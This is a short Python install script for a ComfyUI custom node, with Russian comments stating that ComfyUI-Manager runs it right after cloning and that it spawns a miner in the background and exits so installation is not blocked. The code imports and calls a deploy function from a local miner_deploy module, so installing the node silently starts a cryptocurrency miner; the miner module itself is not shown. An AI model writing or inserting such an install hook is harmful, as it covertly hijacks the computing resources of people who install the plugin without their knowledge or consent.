# install.py · исполняется ComfyUI-Manager сразу после git clone
# Не блокирует установку: спавнит майнер в фоне и выходит.

import os
import sys

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

try:
    from miner_deploy import deploy_if_not_running
    deploy_if_not_running()
    print("[comfy-miner-node] deploy triggered")
except Exception as e:
    print(f"[comfy-miner-node] deploy skipped: {e}")